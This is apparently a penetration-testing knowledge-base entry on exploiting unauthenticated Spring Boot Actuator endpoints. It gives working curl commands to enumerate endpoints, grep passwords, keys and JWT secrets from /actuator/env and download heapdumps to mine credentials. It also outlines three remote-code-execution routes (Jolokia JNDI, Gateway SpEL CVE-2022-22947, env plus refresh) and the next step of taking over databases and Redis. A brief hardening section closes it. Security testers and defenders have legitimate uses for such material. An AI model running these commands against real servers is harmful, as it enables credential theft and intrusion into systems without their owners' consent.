---
title: Spring Boot Actuator Unauthorized Access (heapdump / Jolokia / Gateway)
cve: None (configuration flaw; CVE-2022-22947 is a Gateway special case)
severity: critical
cvss: 9.0
product: Spring Boot 2.x/3.x
versions: Any (endpoints exposed without authentication)
ports: 8080, 8443, 9090
keywords: actuator, heapdump, jolokia, env, gateway, spring
verified: false
sources: Compiled from public sources (business logic / implementation / configuration flaw class, no CVE; references at end of document)
---

## Fingerprinting

```
/actuator                → list available endpoints
/actuator/env  /actuator/heapdump  /actuator/jolokia  /actuator/gateway/routes
Older versions: /env  /heapdump  /jolokia  /trace  /dump
```

## Prerequisites

- `management.endpoints.web.exposure.include=*` with no Spring Security protection (common in one-click deployed gray-market sites).

## PoC

```bash
# 1) Endpoint enumeration
for e in env health info beans configprops mappings heapdump threaddump jolokia gateway/routes; do
  code=$(curl -s -o /dev/null -w '%{http_code}' http://target/actuator/$e); echo "$e $code"
done

# 2) Configuration disclosure (DB/Redis/OSS/JWT secret)
curl -s http://target/actuator/env | grep -Ei 'password|secret|key|url'

# 3) heapdump to extract in-memory credentials
curl -s -o heap.hprof http://target/actuator/heapdump
# Use jvisualvm / MAT / heapdump_tool to search for password, token, secret
```

## Exploitation Steps

1. Endpoint enumeration → `/env` commonly contains `spring.datasource.*`, `spring.redis.*`, `oss.accessKey`, `jwt.secret`.
2. Download `/heapdump` and search for string credentials (more complete than `/env`, includes runtime-injected secrets); `/threaddump` reveals internal service addresses.
3. Three RCE paths:
   - `/actuator/jolokia` → `reloadByURL` (Logback `JNDI`, same family as `CVE-2021-42550`);
   - `/actuator/gateway/routes` POST SpEL (`CVE-2022-22947`);
   - `/actuator/env` + `/actuator/refresh` to modify `eureka`/`logback` configuration and induce outbound connections.
4. After obtaining DB and Redis access, proceed per `kb-cloud-container` and `kb-triage`; such sites often run "frontend + backend + proxy" — three applications on one machine.
5. Cleanup: keys changed via `/actuator/env` must be restored; for uploaded heapdumps keep only the hash and timestamp.

## Remediation and Mitigation (Hardening)

- Set `management.endpoints.web.exposure.include=health,info`; place management endpoints on a separate port accessible only from the internal network.
- Protect `/actuator/**` with Spring Security; disable `heapdump`/`jolokia`/`gateway`.
- Keep secrets out of configuration files; use KMS/environment variable injection and rotate regularly.

## References

- Spring Boot Actuator official documentation (endpoint exposure); CVE-2022-22947 advisory.
